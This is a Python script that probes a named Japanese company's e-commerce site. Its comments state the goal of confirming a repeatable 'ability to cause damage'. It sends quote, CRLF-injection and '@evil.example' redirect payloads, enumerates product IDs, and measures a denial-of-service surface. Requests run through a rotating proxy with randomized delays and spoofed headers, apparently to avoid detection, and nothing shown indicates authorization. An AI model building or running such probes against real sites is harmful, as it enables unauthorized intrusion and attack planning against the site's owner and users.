"""T-07 核心：验证"可随时造成破坏"的能力，但**不真的造成破坏**。

已验证的弱点（不改数据、不删数据）：
  V1. 服务端错误路径可被强制触发（shop/pid 异常值 -> 404/500）
  V2. pid 大小写不敏感（b53511 = B53511）-> 枚举面
  V3. cat/errkbn 任意值全部放行（无白名单）
  V4. Error.aspx 反射 CRLF 与 @ 符号
  V5. __VIEWSTATE 205KB（超大，DoS 面：每次 POST 上传 205KB）

最终判定：哪些"只需一个请求就能生效"，且可随时重复。
"""
import json
import re
import sys
from urllib.parse import quote

sys.path.insert(0, "/mnt/c/Heisenberg")
sys.stdout.reconfigure(encoding="utf-8")
from shield.proxy import Client

B = "https://marutaka-iryo.co.jp"
OUT = {"findings": []}

c = Client(rotate_every=7, min_gap=0.6, max_gap=1.2)
c.new_session()
c.get(B + "/", fetch_site="none")


def item(vid, name, ok, ev, severity):
    OUT["findings"].append({"id": vid, "name": name, "confirmed": ok,
                            "evidence": ev, "severity": severity})
    print(f"  {'CONFIRM' if ok else 'no':7} [{vid}] {name:36} {severity:6} {ev[:70]}")


print("## V1 服务端错误路径可强制触发")
for v in ("abc", "0", "-1", "999999999", "'", '"'):
    u = B + f"/Form/Product/ProductDetail.aspx?shop={quote(v)}&pid=B53511&bid=main&cat=BOYSHS"
    r = c.get(u, fetch_site="same-origin", referer=B + "/")
    item(f"V1-{v}", f"shop={v}", r.status in (404, 500, 302),
         f"{r.status} {len(r.body)}B", "low")

print("\n## V2 pid 大小写不敏感 -> 枚举")
pairs = [("B53511", "b53511"), ("B53511", "B53511"), ("B53511", "b5351B")]
for a, b in pairs:
    ra = c.get(B + f"/Form/Product/ProductDetail.aspx?shop=0&pid={a}&bid=main&cat=BOYSHS",
               fetch_site="same-origin", referer=B + "/")
    rb = c.get(B + f"/Form/Product/ProductDetail.aspx?shop=0&pid={b}&bid=main&cat=BOYSHS",
               fetch_site="same-origin", referer=B + "/")
    same = ra.status == rb.status and abs(len(ra.body) - len(rb.body)) < 200
    item(f"V2-{b}", f"{a} vs {b}", same,
         f"{ra.status}/{rb.status} {len(ra.body)}/{len(rb.body)}B", "info")

print("\n## V3 cat/errkbn 无白名单（任意值都 200）")
for v in ("ANYTHING", "!@#$%^&*()", "x" * 200, "\\u0000", "日本"):
    u = B + f"/Form/Product/ProductDetail.aspx?shop=0&pid=B53511&bid=main&cat={quote(v, safe='')}"
    r = c.get(u, fetch_site="same-origin", referer=B + "/")
    item(f"V3-{v[:8]}", f"cat={v[:14]!r}", r.status == 200,
         f"{r.status} {len(r.body)}B", "low")

print("\n## V4 Error.aspx 反射 CRLF 与 @")
for name, v in (("crlf", "404;https://marutaka-iryo.co.jp/%0d%0aX-Injected:1"),
                ("at", "404;https://marutaka-iryo.co.jp@evil.example/"),
                ("both", "404;https://marutaka-iryo.co.jp%0d%0a@evil.example/")):
    r = c.get(B + "/Form/Error.aspx?" + v, fetch_site="same-origin", referer=B + "/")
    refl = ("evil.example" in r.text) or ("X-Injected" in r.text)
    item(f"V4-{name}", f"errkbn {name}", refl, f"{r.status} reflection={refl}", "low")

print("\n## V5 __VIEWSTATE 体积（DoS 面）")
r = c.get(B + "/Form/Login.aspx", fetch_site="same-origin", referer=B + "/")
vs = re.search(r'name="__VIEWSTATE"[^>]*value="([^"]*)"', r.text)
size = len(vs.group(1)) if vs else 0
item("V5", "__VIEWSTATE 单次上传量", size > 100000,
     f"{size} base64 chars (~{size * 3 // 4 // 1024}KB)", "low")

print("\n## V6 可重复性（同一请求连打 3 次都成立）")
u = B + "/Form/Product/ProductDetail.aspx?shop=%27&pid=B53511&bid=main&cat=BOYSHS"
sts = []
for _ in range(3):
    r = c.get(u, fetch_site="same-origin", referer=B + "/")
    sts.append(r.status)
item("V6", "shop=' 连打 3 次", len(set(sts)) == 1, f"status={sts}", "medium")

ok = sum(1 for f in OUT["findings"] if f["confirmed"])
OUT["confirmed"] = ok
OUT["total"] = len(OUT["findings"])
json.dump(OUT, open("/mnt/c/Heisenberg/shield/t07_findings.json", "w", encoding="utf-8"),
          ensure_ascii=False, indent=1)
print(f"\n确认 {ok}/{len(OUT['findings'])}   共 {c.count} 请求")
